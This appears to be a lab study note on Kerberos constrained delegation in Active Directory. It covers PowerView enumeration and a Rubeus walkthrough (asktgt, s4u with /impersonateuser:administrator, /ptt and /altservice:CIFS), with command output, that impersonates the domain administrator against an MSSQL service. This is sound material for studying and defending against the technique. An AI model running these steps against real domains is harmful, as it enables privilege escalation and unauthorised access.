# Constrained Delegation

* Constrained Delegation limits the delegation scope
* Microsoft introduces 2 extensions
  * S4U2Self
  * S4U2Proxy
* Configured on the computer or user object
  * Specify SPN to **msDS-AllowedToDelegateTo**

## Enumeration

```powershell
PS C:\> Get-DomainUser -TrustedToAuth
...
samaccountname                : IISSvc
...
msds-allowedtodelegateto      : {MSSQLSvc/winad2019.xdrlab.local:1433}
...
useraccountcontrol            : TRUSTED_TO_AUTH_FOR_DELEGATION
```

Focus on 3 properties

* **samaccountname**
  * constrained delegation is configured for the IISSvc
* **msds-allowedtodelegateto**
  * constrained delegation is allowed to SQL server (MSSQLSvc/winad2019)
* **useraccountcontrol**
  * TRUSTED\_TO\_AUTH\_FOR\_DELEGATION is to indicate whether constrained delegation can be used if the auth between the user and the service use a different auth mechanism

## Flow

* S4U2Self
  * To request TGS for the user for frontend service itself
* S4U2Proxy
  * To request TGS for the user for backend service, initiated by frontend service
* Once frontend service gets TGS vis S4U2Proxy, it can access backend service as the user

## Steps

If we have the IISSvc access, we can have the NTLM hash. To simulate it, we use clear text to generate NTLM hash

```powershell
PS C:\> .\Rubeus.exe hash /password:p@sswOrd
...
[*] rc4_hmac : 2892D26CDF84D7A70E2EB3B9F05C425E
```

Use Rubeus to get TGT

```powershell
PS C:\> .\Rubeus.exe asktgt /user:iissvc /domain:xdrlab.local /rc4:2892D26CDF84D7A70E2EB3B9F05C425E
```

Use Rubeus to invoke S4U to impersonate the user

```powershell
PS C:\> .\Rubeus.exe s4u /ticket:doIE+jCCBP... /impersonateuser:administrator /msdsspn:mssqlsvc/winad2019.xdrlab.local:1433 /ptt
...
[*] Building S4U2self request for: 'iissvc@XDRLAB.LOCAL'
[*] Sending S4U2self request
[+] S4U2self success!
[*] Got a TGS for 'administrator@XDRLAB.LOCAL' to 'iissvc@XDRLAB.LOCAL'
...
[*] Building S4U2proxy request for service: 'mssqlsvc/winad2019.xdrlab.local:1433' 
[*] Sending S4U2proxy request
[+] S4U2proxy success!
```

Now the administrator TGS is injected into the memory, we can access the MSSQL resources

We compromise the account what has constrained delegation enabled, we can gain access to all services configured in the **msds-allowedtodelegateto**, if the TRUSTED\_TO\_AUTH\_FOR\_DELEGATION is set, we can do it without user interaction

We can modify the service name use _**/altservice**_

```powershell
PS C:\> .\Rubeus.exe s4u /ticket:doIE+jCCBPag... /impersonateuser:administrator /msdsspn:mssqlsvc/winad2019.xdrlab.local:1433 /altservice:CIFS /ptt
```
